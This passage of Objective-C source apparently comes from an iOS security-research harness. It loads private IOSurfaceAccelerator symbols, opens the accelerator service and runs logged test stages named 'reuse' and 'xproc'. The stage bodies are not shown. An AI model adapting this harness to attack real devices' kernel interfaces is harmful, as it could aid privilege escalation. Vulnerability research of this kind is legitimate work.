            if (strncmp(argv[i], "reuse_ms=", 9) == 0)
                gReuseUs = (uint64_t)strtoull(argv[i] + 9, NULL, 0) * 1000ull;
        }
        if (stages.count == 0) [stages addObject:@"ping"];

        logOpen();
        signal(SIGSEGV, onSignal); signal(SIGBUS, onSignal);
        signal(SIGILL, onSignal);  signal(SIGABRT, onSignal);

        LOG(@"M2S-XP-BEGIN stages=%@ device iOS 27.0", [stages componentsJoinedByString:@","]);

        void *ios = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW | RTLD_LOCAL);
        if (!ios) ios = RTLD_DEFAULT;
        void *ia = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
                          RTLD_NOW | RTLD_LOCAL);
        if (!ia) ia = RTLD_DEFAULT;
#define SYM(h, v, n) do { (v) = (typeof(v))dlsym(h, n); if (!(v)) (v) = (typeof(v))dlsym(RTLD_DEFAULT, n); } while (0)
        SYM(ios, ios_create,     "IOSurfaceCreate");
        SYM(ios, ios_get_id,     "IOSurfaceGetID");
        SYM(ios, ios_get_w,      "IOSurfaceGetWidth");
        SYM(ios, ios_get_h,      "IOSurfaceGetHeight");
        SYM(ios, ios_get_bpr,    "IOSurfaceGetBytesPerRow");
        SYM(ios, ios_get_alloc,  "IOSurfaceGetAllocSize");
        SYM(ios, ios_get_planes, "IOSurfaceGetPlaneCount");
        SYM(ios, ios_get_base,   "IOSurfaceGetBaseAddress");
        SYM(ios, ios_needs_bind, "IOSurfaceNeedsBindAccel");
        SYM(ios, ios_bind_accel, "IOSurfaceBindAccel");
        SYM(ios, ios_lock,       "IOSurfaceLock");
        SYM(ios, ios_unlock,     "IOSurfaceUnlock");
        SYM(ios, ios_machport,   "IOSurfaceCreateMachPort");
        SYM(ia,  ia_create,      "IOSurfaceAcceleratorCreate");
        SYM(ia,  ia_getsvc,      "IOSurfaceAcceleratorGetServiceObject");
        SYM(ia,  ia_transfer,    "IOSurfaceAcceleratorTransferSurface");
#undef SYM

        if (!ios_create || !ia_create) { LOG(@"M2S-XP REFUSE missing symbols"); return 3; }
        gAcc = NULL;
        uint64_t rc = ia_create(kCFAllocatorDefault, NULL, &gAcc);
        LOG(@"M2S-XP accel create rc=0x%08llx acc=%p", (unsigned long long)rc, (void *)gAcc);
        if (!gAcc) { LOG(@"M2S-XP REFUSE no accelerator"); return 3; }
        if (ia_getsvc) {
            uint32_t svc = 0, conn = 0;
            uint64_t g = ia_getsvc(gAcc, &svc, &conn);
            LOG(@"M2S-XP GetServiceObject rc=0x%08llx service=0x%x conn=0x%x",
                (unsigned long long)g, svc, conn);
        }

        for (NSString *st in stages) {
            if ([st isEqualToString:@"ping"]) stagePing();
            else if ([st isEqualToString:@"ctl"]) stageCtl();
            else if ([st isEqualToString:@"reuse"]) stageReuse();
            else if ([st isEqualToString:@"xproc"]) stageXproc();
            LOG(@"M2S-XP ---- stage %@ done, transforms=%d ----", st, gTransforms);
        }

        LOG(@"M2S-XP-END transforms=%d", gTransforms);
        if (gAcc) CFRelease((CFTypeRef)gAcc);
    }
    return 0;
}
